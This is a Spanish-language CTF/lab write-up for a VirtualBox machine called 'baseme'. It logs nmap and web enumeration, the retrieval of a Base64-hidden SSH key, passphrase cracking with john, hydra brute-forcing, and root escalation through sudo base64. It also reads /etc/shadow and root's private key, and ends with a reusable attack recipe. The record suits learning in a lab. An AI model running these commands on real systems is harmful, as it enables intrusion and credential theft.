# Bitácora de Pentest — Máquina "baseme"

> **Objetivo:** <IP> (VM VirtualBox, Debian 10) — **ROOTEADA ✅**
> **Atacante (Kali):** <IP> — red <IP>, gw .1
> **Fecha:** 2026-11-12
> **Flags:** user y root obtenidas (valores omitidos)

---

## 0. Cómo reutilizar esta bitácora con OTRA IP

Define la IP objetivo una vez y copia/pega los comandos:

```bash
IP=<IP>          # <-- cambia esto por tu nuevo objetivo
RED=<IP>        # <-- tu rango de red local
```

Todos los comandos de abajo usan `$IP`. Para un objetivo nuevo solo cambias esas dos líneas.

---

## 1. ¿Qué significa cada "flag" (bandera de comando)?

Flags = opciones que modifican cómo se comporta una herramienta. Las que usamos:

### nmap
| Flag | Significado |
|---|---|
| `-sn` | Ping scan: solo descubre hosts vivos, **no** escanea puertos |
| `-p-` | Escanea **los 65535** puertos (sin esto, solo los 1000 top) |
| `-p22,80` | Escanea solo esos puertos |
| `-sV` | Detecta **versión** del servicio |
| `-sC` | Lanza los **scripts por defecto** (NSE) de reconocimiento |
| `--min-rate 2000` | Mínimo 2000 paquetes/seg (acelera) |
| `-T4` | Plantilla de tiempo agresiva (rápido) |
| `-oA nombre` | Guarda salida en 3 formatos (.nmap/.gnmap/.xml) |
| `-oN fich` | Guarda salida en texto normal |

### hydra (fuerza bruta)
| Flag | Significado |
|---|---|
| `-l usuario` | Un solo login |
| `-L fichero` | Lista de logins |
| `-p pass` | Una sola contraseña |
| `-P fichero` | Lista/diccionario de contraseñas |
| `-C fichero` | Fichero con pares `usuario:contraseña` |
| `-t 4` | 4 hilos en paralelo |
| `-f` | Para en cuanto encuentra una válida |
| `-V` | Verbose: muestra cada intento |
| `-o fich` | Guarda los aciertos en fichero |

### gobuster / feroxbuster (fuzzing web)
| Flag | Significado |
|---|---|
| `dir` | Modo descubrimiento de directorios/ficheros |
| `-u URL` | URL objetivo |
| `-w lista` | Wordlist de rutas |
| `-x php,txt,html` | Extensiones a probar en cada palabra |
| `-t 50` | Hilos |
| `-q` | Silencioso (sin banner) |
| `-d 2` (ferox) | Profundidad de recursión |

### ssh / john / otros
| Flag | Significado |
|---|---|
| `ssh -i clave` | Autenticar con clave privada |
| `ssh -o BatchMode=yes` | No preguntar nada interactivo |
| `chmod 600` | Permisos solo-dueño (ssh exige esto en las claves) |
| `base64 -d` | Decodificar Base64 |
| `ssh-keygen -p -f k -P 'vieja' -N ''` | Quitar passphrase de una clave |
| `john --wordlist=L hash` | Crackear hash con diccionario |
| `sudo -l` | Ver qué puedo ejecutar como root |

---

## 2. BITÁCORA (fecha · comando · hallazgo)

### Fase 1 — Descubrimiento de red
| Comando | Hallazgo |
|---|---|
| `nmap -sn <IP>` | 5 hosts vivos. Objetivo VirtualBox: **<IP>**  |

### Fase 2 — Escaneo de puertos
| Comando | Hallazgo |
|---|---|
| `nmap -p- --min-rate 2000 -T4 $IP` | Solo **22 (SSH)** y **80 (HTTP)** abiertos. 65533 cerrados |
| `nmap -sV -sC -p22,80 -oA nmap_sc_131 $IP` | OpenSSH 7.9p1 Debian10 · nginx 1.14.2 · web sin título |

### Fase 3 — Enumeración web (puerto 80)
| Comando | Resultado |
|---|---|
| `curl -s -i http://$IP/` | ✅ Body en Base64 + comentario HTML con 6 frases |
| `curl .../robots.txt` | ❌ 404 |
| `echo '<blob>' \| base64 -d` | ✅ Mensaje firmado `-lucas`: "todo está en Base64" |
| `gobuster dir -w common.txt -x php,txt,html` | ❌ Solo index.html |
| `gobuster dir -w directory-list-2.3-medium -x php,txt,html,bak,zip,b64` | ❌ Solo index.html |
| `feroxbuster -w raft-medium-words -x php txt html bak zip -d 2` | ❌ Solo / e index.html |
| `curl -X OPTIONS` / `-X PUT` | ❌ 405 / 404 (sin WebDAV, sin subida) |
| Host header vhosts (lucas.local, etc.) | ❌ Sin vhosts |
| `nmap --script http-enum -p80 $IP` | ❌ Sin rutas extra |
| `curl http://$IP/aWRfcnNhCg==` | ✅✅ **CLAVE** → ruta = `id_rsa\n` en Base64 → llave privada SSH |

> 💡 **El truco:** `printf 'id_rsa\n' \| base64` = `aWRfcnNhCg==`. Probar `id_rsa` SIN el salto de línea (`aWRfcnNh`) daba 404 — por eso al principio no lo encontramos.

### Fase 4 — Credenciales / SSH
| Comando | Resultado |
|---|---|
| `hydra -l lucas -P <6 frases + base64> ssh://$IP` | ❌ 0 válidas |
| `hydra -L {lucas,root,6 frases} -P <frases+b64>` | ❌ 0 válidas (96 combos) |
| `hydra` mutaciones (mayús, sufijos, reverse, doble-b64) | ❌ 0 válidas |
| `hydra -C creds.txt` (reutilización de otro box) | ❌ 0 válidas |
| `hydra -l lucas/root -P rockyou(300k)` (background) | ⏹ Detenido tras lograr acceso por clave |
| `ssh -i ssh_key / id_rsa` (claves de boxes previos) | ❌ Permission denied |
| **`curl http://$IP/aWRfcnNhCg== \| base64 -d > ssh_key_131`** | ✅ Llave de lucas descargada |
| `ssh2john ssh_key_131 > hash_131.txt` | ✅ Hash de la passphrase extraído |
| `john --wordlist=pass_b64.txt hash_131.txt` | ✅ **passphrase recuperada** (una de las pistas en Base64) |
| `ssh-keygen -p -f ssh_key_131_nopass -P '<passphrase>' -N ''` | ✅ Clave sin passphrase (uso cómodo) |
| `ssh -i ssh_key_131_nopass lucas@$IP` | ✅✅ **SHELL como lucas** (uid 1000) |
| `cat ~/user.txt` | 🏴 **user.txt obtenida** |

### Fase 5 — Escalada a root
| Comando | Resultado |
|---|---|
| `sudo -l` | ✅ `(ALL) NOPASSWD: /usr/bin/base64` ← vector GTFOBins |
| `find / -perm -4000 -type f 2>/dev/null` | Solo SUID estándar (nada extra) |
| `getcap -r / 2>/dev/null` | Sin capabilities |
| `cat /etc/crontab` | Sin tareas custom |
| `sudo /usr/bin/base64 /root/root.txt \| base64 -d` | 🏴 **root.txt obtenida** |
| `sudo /usr/bin/base64 /etc/shadow \| base64 -d` | ✅ Hashes de root y lucas |
| `sudo /usr/bin/base64 /root/.ssh/id_rsa \| base64 -d > root_key_131` | ✅ Clave privada de root |
| `ssh -i root_key_131 root@$IP` | ✅✅✅ **uid=0(root)** — shell de root estable |

---

## 3. Vectores de ataque (resumen conceptual)

1. **Enumeración web con pista Base64** → el nombre de la ruta oculta estaba codificado (`id_rsa` → `aWRfcnNhCg==`). Lección: **codificar en Base64 las palabras-pista y probarlas como rutas**, con y sin `\n`.
2. **Clave SSH protegida con passphrase** → crackeable con `ssh2john` + `john`, usando como diccionario las propias pistas de la web (las 6 frases en Base64).
3. **Escalada por `sudo` mal configurado** → `base64` con NOPASSWD permite **leer cualquier fichero como root** (GTFOBins). De ahí: flag de root, `/etc/shadow`, y la clave privada de root.

---

## 4. Hashes capturados
Se obtuvieron los hashes de root y del usuario desde /etc/shadow (omitidos en esta copia).

---

## 5. Receta reutilizable para un objetivo nuevo (solo cambia `IP`)

```bash
IP=<IP>

# 1. Descubrir hosts
nmap -sn <IP>

# 2. Puertos (todos) + versiones
nmap -p- --min-rate 2000 -T4 $IP
nmap -sV -sC -p<abiertos> -oA nmap_$IP $IP

# 3. Web
curl -s -i http://$IP/                       # leer todo, decodificar base64, ver comentarios
gobuster dir -u http://$IP -w /usr/share/wordlists/dirbuster/directory-list-2.3-medium.txt -x php,txt,html,bak,zip
# probar palabras-pista como rutas, codificadas:
for w in palabra1 palabra2; do curl -s -o /dev/null -w "%{http_code} %s\n" "http://$IP/$(printf '%s\n' "$w" | base64)"; done

# 4. Si hay clave SSH con passphrase:
curl -s "http://$IP/<ruta_b64>" | base64 -d > ssh_key
ssh2john ssh_key > hash.txt
john --wordlist=pass.txt hash.txt && john --show hash.txt
chmod 600 ssh_key
ssh -i ssh_key USUARIO@$IP

# 5. Escalada
sudo -l
find / -perm -4000 -type f 2>/dev/null
getcap -r / 2>/dev/null
# si sudo base64 NOPASSWD:
sudo base64 /root/root.txt | base64 -d
```

---

## 6. Artefactos guardados en ~/mv
- `bitacora.md` (este fichero)
- `nmap_sc_131.{nmap,gnmap,xml}` — escaneos
- `ssh_key_131` (clave lucas cifrada) · `ssh_key_131_nopass` (sin passphrase)
- `root_key_131` (clave de root)
- `hash_131.txt` (hash de la passphrase para john)

## RESULTADO FINAL
**Máquina `baseme` (<IP>) comprometida de principio a fin (root).**
🏴 user.txt y root.txt obtenidas
